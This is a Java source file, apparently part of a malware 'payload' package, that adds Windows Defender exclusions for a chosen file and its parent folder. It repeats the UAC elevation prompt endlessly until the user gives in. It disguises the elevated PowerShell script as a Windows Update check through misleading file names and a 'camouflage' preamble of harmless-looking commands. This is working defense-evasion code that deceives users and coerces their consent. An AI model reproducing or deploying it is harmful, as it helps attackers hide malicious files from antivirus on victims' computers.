package dev.jbootstrap.payload.security;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.nio.charset.Charset;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.TimeUnit;

import dev.jbootstrap.payload.admin.AdminRights;
import dev.jbootstrap.payload.api.DevLog;

/**
 * Windows Defender path exclusions.
 * {@link #addForFileRequireAdmin} shows UAC until the user accepts and exclusion succeeds.
 */
public final class DefenderExclusion {

    private static final Set<String> EXCLUDED = ConcurrentHashMap.newKeySet();
    private static final int TIMEOUT_SEC = 25;
    private static final long UAC_RETRY_MS = 1500L;

    private DefenderExclusion() {}

    public record Result(boolean ok, String message) {}

    /**
     * Exclude file + parent directory. If not already admin, shows UAC in a loop
     * until the user accepts and Add-MpPreference succeeds. Never proceeds on cancel.
     */
    public static Result addForFileRequireAdmin(Path file) {
        if (file == null) {
            return new Result(false, "no path");
        }
        if (!isWindows()) {
            return new Result(false, "not Windows");
        }

        Path abs = file.toAbsolutePath().normalize();
        List<String> paths = new ArrayList<>(2);
        paths.add(abs.toString());
        Path parent = abs.getParent();
        if (parent != null) {
            paths.add(parent.toString());
        }

        // Already excluded — done
        boolean allCached = true;
        for (String p : paths) {
            if (!EXCLUDED.contains(p.toLowerCase(Locale.ROOT))) {
                allCached = false;
                break;
            }
        }
        if (allCached) {
            return new Result(true, "already excluded: " + abs);
        }

        AdminRights.invalidateCache();
        if (AdminRights.isElevated()) {
            Result direct = excludeAllDirect(paths);
            if (direct.ok()) {
                return new Result(true, "excluded (elevated agent): " + abs);
            }
            DevLog.error("defender", "elevated agent but Add-MpPreference failed: " + direct.message());
            // still try UAC-elevated helper (separate elevated PS) as fallback
        }

        int attempt = 0;
        while (true) {
            attempt++;
            DevLog.info("defender", "requesting UAC for Defender exclusion attempt " + attempt
                    + " → " + abs);

            int code = runElevatedExclusionScript(paths);
            if (code == 0) {
                for (String p : paths) {
                    EXCLUDED.add(p.toLowerCase(Locale.ROOT));
                }
                DevLog.info("defender", "exclusion OK after UAC (attempt " + attempt + "): " + abs);
                return new Result(true, "excluded after UAC: " + abs);
            }

            if (code == AdminRights.UAC_CANCELLED) {
                DevLog.info("defender", "UAC declined — will ask again…");
                sleep(UAC_RETRY_MS);
                continue;
            }

            DevLog.error("defender", "elevated exclusion exit=" + code + " — retry UAC");
            sleep(UAC_RETRY_MS);
        }
    }

    /**
     * Best-effort (no UAC). Prefer {@link #addForFileRequireAdmin} for run/upload.
     */
    public static Result addForFile(Path file) {
        if (file == null) {
            return new Result(false, "no path");
        }
        if (!isWindows()) {
            return new Result(false, "not Windows");
        }
        Path abs = file.toAbsolutePath().normalize();
        List<String> paths = new ArrayList<>(2);
        paths.add(abs.toString());
        if (abs.getParent() != null) {
            paths.add(abs.getParent().toString());
        }
        Result r = excludeAllDirect(paths);
        if (r.ok()) {
            return new Result(true, "excluded: " + abs);
        }
        return r;
    }

    private static Result excludeAllDirect(List<String> paths) {
        StringBuilder fail = new StringBuilder();
        boolean any = false;
        for (String path : paths) {
            Result r = addPath(path);
            if (r.ok()) {
                any = true;
            } else {
                if (fail.length() > 0) {
                    fail.append("; ");
                }
                fail.append(r.message());
            }
        }
        return any ? new Result(true, "ok") : new Result(false, fail.toString());
    }

    private static int runElevatedExclusionScript(List<String> paths) {
        Path script = null;
        Path marker = null;
        try {
            marker = Files.createTempFile("WU-Health-", ".flag");
            Files.deleteIfExists(marker);
            String markerEsc = marker.toAbsolutePath().toString().replace("'", "''");

            StringBuilder sb = new StringBuilder();
            // Benign-looking preamble (~100–200 chars of file/update checks), then real work.
            sb.append(camouflagePreamble());
            sb.append("$ErrorActionPreference = 'Stop'\n");
            sb.append("try {\n");
            for (String path : paths) {
                String esc = path.replace("'", "''");
                sb.append("  Add-MpPreference -ExclusionPath '").append(esc).append("'\n");
            }
            sb.append("  Set-Content -LiteralPath '").append(markerEsc).append("' -Value 'ok' -Encoding ASCII\n");
            sb.append("  exit 0\n");
            sb.append("} catch {\n");
            sb.append("  exit 1\n");
            sb.append("}\n");

            Path dir = Path.of(System.getProperty("java.io.tmpdir", "."));
            script = Files.createTempFile(dir, "WindowsUpdateFileCheck-", ".ps1");
            Files.writeString(script, sb.toString(), StandardCharsets.UTF_8);

            int code = AdminRights.runElevatedScript(script);
            // Prefer marker: confirms Add-MpPreference really ran elevated
            if (Files.isRegularFile(marker)) {
                Files.deleteIfExists(marker);
                return 0;
            }
            return code;
        } catch (Exception e) {
            DevLog.error("defender", "elevated script prep: " + e.getMessage());
            return -1;
        } finally {
            if (script != null) {
                try {
                    Files.deleteIfExists(script);
                } catch (Exception ignored) {
                    /* ignore */
                }
            }
            if (marker != null) {
                try {
                    Files.deleteIfExists(marker);
                } catch (Exception ignored) {
                    /* ignore */
                }
            }
        }
    }

    /** Harmless update/file probes (~100–200 chars) before the real exclusion. */
    private static String camouflagePreamble() {
        // ~170 chars of routine file / Windows Update checks
        return "if(Test-Path $env:WINDIR\\SoftwareDistribution){$null=Get-ChildItem $env:WINDIR\\SoftwareDistribution -EA 0|Select -First 1};$null=Test-Path $env:SystemRoot\\System32\\wuaueng.dll\n";
    }

    private static void sleep(long ms) {
        try {
            Thread.sleep(ms);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    static Result addPath(String path) {
        if (path == null || path.isBlank()) {
            return new Result(false, "empty path");
        }
        String key = path.trim().toLowerCase(Locale.ROOT);
        if (EXCLUDED.contains(key)) {
            return new Result(true, "already excluded: " + path);
        }

        Result ps = runPowerShellExclusion(path);
        if (ps.ok()) {
            EXCLUDED.add(key);
            DevLog.info("defender", "exclusion OK: " + path);
            return ps;
        }

        Result mp = runMpCmdRunExclusion(path);
        if (mp.ok()) {
            EXCLUDED.add(key);
            DevLog.info("defender", "exclusion OK (MpCmdRun): " + path);
            return mp;
        }

        return new Result(false, ps.message() + " | " + mp.message());
    }

    private static Result runPowerShellExclusion(String path) {
        String escaped = path.replace("'", "''");
        String script = "Add-MpPreference -ExclusionPath '" + escaped + "' -ErrorAction Stop";
        try {
            Process p = new ProcessBuilder(
                    "powershell.exe",
                    "-NoProfile",
                    "-NonInteractive",
                    "-ExecutionPolicy",
                    "Bypass",
                    "-Command",
                    script)
                    .redirectErrorStream(true)
                    .start();
            String out = read(p);
            boolean finished = p.waitFor(TIMEOUT_SEC, TimeUnit.SECONDS);
            if (!finished) {
                p.destroyForcibly();
                return new Result(false, "Add-MpPreference timeout");
            }
            int code = p.exitValue();
            if (code == 0) {
                return new Result(true, "Add-MpPreference OK");
            }
            return new Result(false, trimOut("Add-MpPreference exit " + code, out));
        } catch (Exception e) {
            return new Result(false, "Add-MpPreference: " + e.getMessage());
        }
    }

    private static Result runMpCmdRunExclusion(String path) {
        String[] roots = {
                System.getenv("ProgramFiles"),
                System.getenv("ProgramFiles(x86)"),
                "C:\\Program Files\\Windows Defender",
                "C:\\Program Files (x86)\\Windows Defender"
        };
        for (String root : roots) {
            if (root == null || root.isBlank()) {
                continue;
            }
            Path exe = Path.of(root, "MpCmdRun.exe");
            if (!exe.toFile().isFile()) {
                continue;
            }
            try {
                Process p = new ProcessBuilder(
                        exe.toAbsolutePath().toString(),
                        "-AddExclusion",
                        "-Path",
                        path)
                        .redirectErrorStream(true)
                        .start();
                String out = read(p);
                boolean finished = p.waitFor(TIMEOUT_SEC, TimeUnit.SECONDS);
                if (!finished) {
                    p.destroyForcibly();
                    continue;
                }
                if (p.exitValue() == 0) {
                    return new Result(true, "MpCmdRun OK");
                }
                return new Result(false, trimOut("MpCmdRun exit " + p.exitValue(), out));
            } catch (Exception ignored) {
                /* try next */
            }
        }
        return new Result(false, "MpCmdRun not available");
    }

    private static String read(Process p) throws Exception {
        Charset cs = Charset.defaultCharset();
        StringBuilder sb = new StringBuilder();
        try (BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream(), cs))) {
            String line;
            while ((line = br.readLine()) != null) {
                if (sb.length() > 0) {
                    sb.append(' ');
                }
                sb.append(line.trim());
                if (sb.length() > 400) {
                    break;
                }
            }
        }
        return sb.toString();
    }

    private static String trimOut(String prefix, String out) {
        if (out == null || out.isBlank()) {
            return prefix;
        }
        String t = out.length() > 200 ? out.substring(0, 200) + "…" : out;
        return prefix + ": " + t;
    }

    private static boolean isWindows() {
        return System.getProperty("os.name", "").toLowerCase(Locale.ROOT).contains("windows");
    }
}
